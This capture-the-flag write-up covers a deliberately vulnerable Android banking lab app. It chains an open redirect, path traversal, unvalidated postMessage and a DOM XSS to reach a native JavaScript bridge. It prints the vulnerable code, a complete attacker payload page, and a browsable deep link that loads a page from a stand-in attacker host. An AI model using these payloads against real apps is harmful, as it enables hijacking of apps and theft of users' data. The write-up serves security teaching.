# BankingHell (Northstar Bank) — WebView-based Android app 4 Bugs chain writeup

**Target:** Northstar Bank 1.1 (org.northstar.banklab)  
**Goal:** Chain 4 Bugs to exfiltrate sensitive data (the flag) from a simple clic on a browser web page 

## Bug 1: Open redirect via exported browsable intent

The exported activity accepts `ACTION_VIEW` and `CATEGORY_BROWSABLE` links for `northstar://offers`. The caller controls its url query parameter. The local bank site has a partner-offer endpoint that returns an HTTP 302 to the caller-supplied link value. It checks only the scheme prefix, not the destination host.

**AndroidManifest.xml**

~~~xml
<intent-filter>
    <action android:name="android.intent.action.VIEW" />
    <category android:name="android.intent.category.DEFAULT" />
    <category android:name="android.intent.category.BROWSABLE" />
    <data android:scheme="northstar" android:host="offers" />
</intent-filter>
~~~

**LabHttpServer.java**

~~~java
if ("/partners/offer".equals(path)) {
    String destination = url.getQueryParameter("link");
    if (destination == null || !(destination.startsWith("http://") || destination.startsWith("https://"))) {
        respond(socket, "400 Bad Request", "text/plain", "Missing destination".getBytes(StandardCharsets.UTF_8), null);
    } else {
        respond(socket, "302 Found", "text/plain", new byte[0], destination.replace("\r", "").replace("\n", ""));
    }
}
~~~

A direct deep link to this route is rejected by the activity's path check, so it can't be called via a direct call. An other bug is needed to reach the redirect through the browsable intent.

## Bug 2: Path traversal leads to WebView hijacking

The activity validates the **raw URL string** with a /rewards/ prefix. The site later normalizes the path before routing it. The raw `/rewards/../partners/offer` path passes validation and resolves to `/partners/offer`.

**MainActivity.java**

~~~java
String target = data.getQueryParameter("url");
if (target != null && target.startsWith(LabHttpServer.ORIGIN + "/rewards/")) {
    openOffers(target);
} else {
    openOffers(LabHttpServer.ORIGIN + "/rewards/overview");
}
~~~

**LabHttpServer.java**

~~~java
path = java.net.URI.create(url.getPath()).normalize().getPath();
~~~

The accepted URL loads into a JavaScript-enabled WebView that follows the 302. This first WebView has no native interface.

~~~java
offerWeb.getSettings().setJavaScriptEnabled(true);
offerWeb.getSettings().setSupportMultipleWindows(true);
offerWeb.getSettings().setJavaScriptCanOpenWindowsAutomatically(true);
offerWeb.setWebViewClient(new WebViewClient());
offerWeb.loadUrl(url);
~~~

**Observed behavior:** A direct outbound deep link displayed the normal rewards page. The path traversal variant loaded an external page in the offers WebView.

## Bug 3: postMessage without origin validation

The offers WebView allows `window.open()`. Its popup callback creates the private statement WebView, giving the attacker page a Window reference to which it can send messages.

**MainActivity.java**

~~~java
@Override public boolean onCreateWindow(WebView view, boolean isDialog, boolean isUserGesture, Message resultMsg) {
    if (view != offerWeb || statementPanel != null) return false;
    openStatement(resultMsg);
    return true;
}
~~~

The statement page consumes message data without checking `event.origin` or `event.source`.

**statement.html**

~~~javascript
window.addEventListener('message', function (event) {
  if (event.data && typeof event.data.html === 'string') {
    document.getElementById('banker-note').innerHTML = event.data.html;
  }
});
~~~

The attacker-controlled offers page can send an html value with `statement.postMessage({html: ...}, '*')`.

## Bug 4: DOM XSS via postMessage leads to internal native bridge access

The `innerHTML` assignment in Bug 3 is a DOM XSS sink. An injected `img` element with an `onerror` handler executes in the statement page. The app attaches `StatementService` only after the trusted statement URL loads, then reloads the page so JavaScript can call it.

**MainActivity.java**

~~~java
if (LabHttpServer.STATEMENT_URL.equals(url) && !bridgeInstalled) {
    view.addJavascriptInterface(new StatementService(), "StatementService");
    bridgeInstalled = true;
    view.reload();
}
~~~

The interface exposes an annotated flag() method:

~~~java
@JavascriptInterface public String flag() {
    int[] encoded = {60,13,9,8,13,53,181,225,243,250,203,248,227,134,227,242,172,142,141,128,165,217,154,134};
    char[] result = new char[encoded.length];
    for (int i = 0; i < encoded.length; i++) result[i] = (char) (encoded[i] ^ ((0x5a + i * 7) & 0xff));
    return new String(result);
}
~~~

The injected handler can display the result inside the statement WebView:

~~~html
<img src="/missing" onerror="document.body.innerText=StatementService.flag()">
~~~

The first WebView reports StatementService as undefined. The injected handler in the second WebView can call it.

## End-to-end reproduction

Save this as `payload.html` on a loopback or external server:

~~~html
<!doctype html>
<html lang="en">
<meta name="viewport" content="width=device-width, initial-scale=1">
<h1>Rewards preview</h1>
<button id="open">View statement</button>
<p id="status"></p>
<script>
document.getElementById('status').textContent =
  'Offers bridge: ' + typeof StatementService;

document.getElementById('open').onclick = function () {
  const statement = window.open(
    'http://127.0.0.1:39991/secure/statement', 'statement');
  if (!statement) return;

  const html = '<img src="/missing" onerror="document.body.innerText=StatementService.flag()">';
  let attempts = 0;
  const timer = setInterval(function () {
    if (statement.closed || ++attempts > 40) {
      clearInterval(timer);
      return;
    }
    statement.postMessage({html: html}, '*');
  }, 500);
};
</script>
</html>
~~~

If loopback server, from the directory containing payload.html, serve it and forward device port 8000 to the host:

~~~bash
python3 -m http.server 8000 --bind 127.0.0.1
~~~

~~~bash
adb reverse tcp:8000 tcp:8000
~~~

Based on the Bug 1 and Bug 2 code analysis:

The browsable intent WebView hijacking look like:

```
northstar://offers?url=http://127.0.0.1:39991/rewards/../partners/offer?link=<DoubleURIEncoded_AttackerDomain>
```

As this intent is browsable, it can be opened from any browser web page.

Exemple:

~~~html
<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <title>WebView Hijacking initial vector</title>
</head>
<body>
    <a href="northstar://offers?url=http://127.0.0.1:39991/rewards/../partners/offer?link=https%253A%252F%252Fattacker.xyz%252Fexploit.html">Open exploit page in the northstar app</a>
</body>
</html>
~~~

<img width="405" height="359" alt="image" src="https://github.com/user-attachments/assets/2eced997-d597-4ddc-88df-c8cd3dca6743" />

Open the printed URI and unlock with the PIN

<img width="408" height="692" alt="image" src="https://github.com/user-attachments/assets/b408d683-fe1b-4bb2-ae82-47c5c8a5aae8" />

The attacker page should report Offers bridge: undefined as the the Javascript isn't exposed in this webview. 

<img width="408" height="692" alt="image" src="https://github.com/user-attachments/assets/f767140f-0fde-4906-a9b8-3ed2029cf653" />

Tap **View statement** to send the postMessage message containing the payload and the statement popup should display:

~~~text
flag{H1jack_M3_1f_U_C4n}
~~~

<img width="408" height="692" alt="image" src="https://github.com/user-attachments/assets/25cc33e9-f5e2-422b-b5b3-921231be39c3" />
